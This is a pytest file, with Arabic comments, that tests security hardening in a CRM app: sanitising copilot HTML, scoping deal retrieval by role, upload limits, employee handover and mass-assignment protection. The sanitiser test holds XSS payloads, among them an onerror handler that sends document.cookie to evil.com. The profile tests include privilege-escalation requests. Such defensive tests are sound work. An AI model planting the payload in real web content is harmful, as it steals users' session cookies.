"""
NexusCRM — Strict Architectural Hardening Tests for Screens 6, 7, and 8:
- Screen 6: AI Copilot & Multimodal Extraction (/ai & /copilot)
- Screen 7: Team Management & Atomic Workload Handover (/team)
- Screen 8: Profile Self-Service & Mass-Assignment Protection (/profile)
"""

from decimal import Decimal

import pytest
from httpx import AsyncClient
from sqlalchemy.ext.asyncio import AsyncSession

from nexuscrm.core.config import settings
from nexuscrm.core.security import (
    create_access_token,
    hash_password,
    sanitize_copilot_html,
)
from nexuscrm.modules.auth.models import User, UserRole
from nexuscrm.modules.contacts.models import Contact
from nexuscrm.modules.pipeline.models import Deal, DealStage
from nexuscrm.modules.team.service import atomic_suspend_and_handover_user
from nexuscrm.modules.tickets.models import Ticket, TicketPriority, TicketStatus

# ==============================================================================
# 1. اختبارات الشاشة رقم 6: المساعد الذكي والاستخراج متعدد الوسائط (/ai & /copilot)
# ==============================================================================


def test_sanitize_copilot_html_removes_scripts_and_malicious_tags():
    """
    التحقق الصارم من تطهير مخرجات المساعد الذكي من وسوم <script> والسمات التنفيذية لمنع XSS.
    """
    dirty_html = (
        "<p>مرحباً بك! <script>alert('xss')</script> "
        "<img src=x onerror=\"fetch('http://evil.com/cookie?c='+document.cookie)\"> "
        '<iframe src="javascript:alert(1)"></iframe> '
        "<strong>هذا نص عريض آمن</strong> <code>كود برمجي</code></p>"
    )
    cleaned = sanitize_copilot_html(dirty_html)

    assert "<script" not in cleaned
    assert "onerror" not in cleaned
    assert "<iframe" not in cleaned
    assert "alert" not in cleaned
    assert "<strong>هذا نص عريض آمن</strong>" in cleaned
    assert "<code>كود برمجي</code>" in cleaned


@pytest.mark.asyncio
async def test_copilot_rag_scopes_deals_to_agent(db_session: AsyncSession, test_user: User):
    """
    التحقق من عزل الصلاحيات في استرجاع الصفقات (RAG RBAC Scoping):
    المندوب لا يرى إلا صفقاته الخاصة، بينما يرى المدير كافة الصفقات.
    """
    from nexuscrm.modules.ai.copilot_service import copilot_service

    # إنشاء مندوب آخر ومدير
    other_agent = User(
        email="other_agent@nexuscrm.com",
        hashed_password=hash_password("Pass123!"),
        full_name="Other Agent",
        role=UserRole.AGENT,
        is_active=True,
    )
    db_session.add(other_agent)
    await db_session.flush()

    contact = Contact(name="عميل تجريبي", email="contact_rag@example.com")
    db_session.add(contact)
    await db_session.flush()

    # صفقة للمستخدم الحالي وصفقة للآخر
    my_deal = Deal(
        title="صفقة المندوب الحالي الحصرية",
        value=Decimal("50000"),
        stage=DealStage.QUALIFIED,
        contact_id=contact.id,
        assigned_to_user_id=test_user.id,
    )
    other_deal = Deal(
        title="صفقة المندوب الآخر السرية",
        value=Decimal("150000"),
        stage=DealStage.QUALIFIED,
        contact_id=contact.id,
        assigned_to_user_id=other_agent.id,
    )
    db_session.add_all([my_deal, other_deal])
    await db_session.commit()

    # 1. المندوب يسأل عن الصفقات
    test_user.role = UserRole.AGENT
    agent_deals = await copilot_service._retrieve_relevant_deals(
        query="صفقة",
        current_user=test_user,
        session=db_session,
        limit=10,
    )
    deal_ids_seen_by_agent = [d.id for d in agent_deals]
    assert my_deal.id in deal_ids_seen_by_agent
    assert other_deal.id not in deal_ids_seen_by_agent, (
        "يُمنع كشف صفقات الزملاء للمندوب عبر Copilot!"
    )

    # 2. المدير يسأل عن الصفقات
    test_user.role = UserRole.ADMIN
    admin_deals = await copilot_service._retrieve_relevant_deals(
        query="صفقة",
        current_user=test_user,
        session=db_session,
        limit=10,
    )
    deal_ids_seen_by_admin = [d.id for d in admin_deals]
    assert my_deal.id in deal_ids_seen_by_admin
    assert other_deal.id in deal_ids_seen_by_admin


@pytest.mark.asyncio
async def test_ai_multimodal_upload_5mb_limit(client: AsyncClient, test_user: User):
    """
    التحقق من رفض الملفات التي تتجاوز سقف 5MB في مسار الاستخراج متعدد الوسائط بكود 400.
    """
    test_user.role = UserRole.ADMIN
    token = create_access_token(subject=test_user.id)
    client.cookies.set(settings.COOKIE_NAME, token)

    oversized_data = b"0" * (5 * 1024 * 1024 + 1024)  # 5MB + 1KB
    files = {"audio_file": ("huge_recording.mp3", oversized_data, "audio/mp3")}
    resp = await client.post("/ai/extract", files=files)
    assert resp.status_code == 400
    assert "يتجاوز الحد الأقصى المسموح به" in resp.text


# ==============================================================================
# 2. اختبارات الشاشة رقم 7: إدارة الفريق ونقل العهدة الذري (/team)
# ==============================================================================


@pytest.mark.asyncio
async def test_suspend_employee_with_active_deals_requires_handover(
    db_session: AsyncSession, test_user: User
):
    """
    التحقق من منع إيقاف حساب موظف في عهدته صفقات نشطة أو تذاكر مفتوحة بدون بديل بكود 409 Conflict.
    """
    test_user.role = UserRole.ADMIN

    # موظف مستهدف للإيقاف
    agent = User(
        email="agent_to_suspend@nexuscrm.com",
        hashed_password=hash_password("Pass123!"),
        full_name="Agent Custody",
        role=UserRole.AGENT,
        is_active=True,
    )
    db_session.add(agent)
    await db_session.flush()

    contact = Contact(name="عميل اختبار العهدة", email="custody@test.com")
    db_session.add(contact)
    await db_session.flush()

    # إسناد صفقة نشطة للموظف
    active_deal = Deal(
        title="صفقة نشطة في عهدة الموظف",
        value=Decimal("20000"),
        stage=DealStage.PROPOSAL,
        contact_id=contact.id,
        assigned_to_user_id=agent.id,
    )
    db_session.add(active_deal)
    await db_session.commit()

    # محاولة إيقافه بدون تحديد بديل
    with pytest.raises(Exception) as exc_info:
        await atomic_suspend_and_handover_user(
            session=db_session,
            actor=test_user,
            target_user_id=agent.id,
            reassign_to_user_id=None,
        )

    assert "409" in str(exc_info.value) or "صفقات نشطة" in str(exc_info.value)


@pytest.mark.asyncio
async def test_suspend_employee_with_handover_transfers_deals_and_invalidates_session(
    db_session: AsyncSession, test_user: User
):
    """
    التحقق من نجاح إيقاف الموظف مع النقل الذري لكافة صفقاته وتذاكره للبديل ورفع token_version.
    """
    test_user.role = UserRole.ADMIN

    agent = User(
        email="agent_retiring@nexuscrm.com",
        hashed_password=hash_password("Pass123!"),
        full_name="Retiring Agent",
        role=UserRole.AGENT,
        is_active=True,
        token_version=1,
    )
    backup_agent = User(
        email="backup_agent@nexuscrm.com",
        hashed_password=hash_password("Pass123!"),
        full_name="Backup Agent",
        role=UserRole.AGENT,
        is_active=True,
    )
    db_session.add_all([agent, backup_agent])
    await db_session.flush()

    contact = Contact(name="عميل النقل", email="handover@test.com")
    db_session.add(contact)
    await db_session.flush()

    deal = Deal(
        title="صفقة النقل الذري",
        value=Decimal("75000"),
        stage=DealStage.NEGOTIATION,
        contact_id=contact.id,
        assigned_to_user_id=agent.id,
    )
    ticket = Ticket(
        subject="تذكرة النقل الذري",
        priority=TicketPriority.HIGH,
        status=TicketStatus.OPEN,
        contact_id=contact.id,
        assigned_to_user_id=agent.id,
    )
    db_session.add_all([deal, ticket])
    await db_session.commit()

    # تنفيذ الإيقاف الذري مع نقل العهدة
    res = await atomic_suspend_and_handover_user(
        session=db_session,
        actor=test_user,
        target_user_id=agent.id,
        reassign_to_user_id=backup_agent.id,
    )
    await db_session.commit()

    assert res["transferred_deals"] == 1
    assert res["transferred_tickets"] == 1

    # التحقق من أن الحساب أصبح معطلاً وتم رفع إصدار التوكن
    await db_session.refresh(agent)
    assert agent.is_active is False
    assert agent.token_version == 2

    # التحقق من انتقال الصفقة والتذكرة للموظف البديل
    await db_session.refresh(deal)
    await db_session.refresh(ticket)
    assert deal.assigned_to_user_id == backup_agent.id
    assert ticket.assigned_to_user_id == backup_agent.id


# ==============================================================================
# 3. اختبارات الشاشة رقم 8: الملف الشخصي والأمان الذاتي (/profile)
# ==============================================================================


@pytest.mark.asyncio
async def test_mass_assignment_role_in_profile_rejected_with_422(
    client: AsyncClient, test_user: User
):
    """
    التحقق الصارم من رفض تعديل حقل الصلاحية (role) أو الحصة (monthly_quota)
    عبر مسار تحديث الملف الشخصي (/profile/info) بكود 422 (Mass-Assignment Protection).
    """
    test_user.role = UserRole.AGENT
    token = create_access_token(subject=test_user.id)
    client.cookies.set(settings.COOKIE_NAME, token)

    # محاولة خبيثة لترقية الحساب إلى ADMIN عبر طلب JSON
    resp = await client.patch(
        "/profile/info",
        json={
            "full_name": "Agent Trying To Be Admin",
            "role": "admin",  # حقل محظور في المخطط المغلق
        },
    )
    assert resp.status_code == 422
    data = resp.json()
    assert "role" in str(data)

    # محاولة خبيثة أخرى عبر Form
    resp_form = await client.patch(
        "/profile/info",
        data={
            "full_name": "Agent Trying To Be Admin",
            "monthly_quota": "0",  # حقل محظور
        },
    )
    assert resp_form.status_code == 422


@pytest.mark.asyncio
async def test_profile_update_valid_fields_succeeds(
    client: AsyncClient, test_user: User, db_session: AsyncSession
):
    """
    التحقق من قبول وتحديث الحقول المسموحة فقط في الملف الشخصي بنجاح.
    """
    test_user.role = UserRole.AGENT
    token = create_access_token(subject=test_user.id)
    client.cookies.set(settings.COOKIE_NAME, token)

    resp = await client.patch(
        "/profile/info",
        json={
            "full_name": "اسم معتمد حديث",
            "phone": "+201012345678",
            "timezone": "Asia/Riyadh",
            "telegram_chat_id": "987654321",
        },
    )
    assert resp.status_code == 303 or resp.status_code == 200

    await db_session.refresh(test_user)
    assert test_user.full_name == "اسم معتمد حديث"
    assert test_user.phone == "+201012345678"
    assert test_user.timezone == "Asia/Riyadh"
    assert test_user.telegram_chat_id == "987654321"


@pytest.mark.asyncio
async def test_invalid_telegram_chat_id_rejected_with_422(client: AsyncClient, test_user: User):
    """
    التحقق من رفض معرف تيليجرام غير الرقمي (حقن أو صيغة غير صحيحة).
    """
    test_user.role = UserRole.AGENT
    token = create_access_token(subject=test_user.id)
    client.cookies.set(settings.COOKIE_NAME, token)

    resp = await client.patch(
        "/profile/info",
        json={
            "full_name": "المستخدم التجريبي",
            "telegram_chat_id": "bot_hacker_injection_123",
        },
    )
    assert resp.status_code == 422
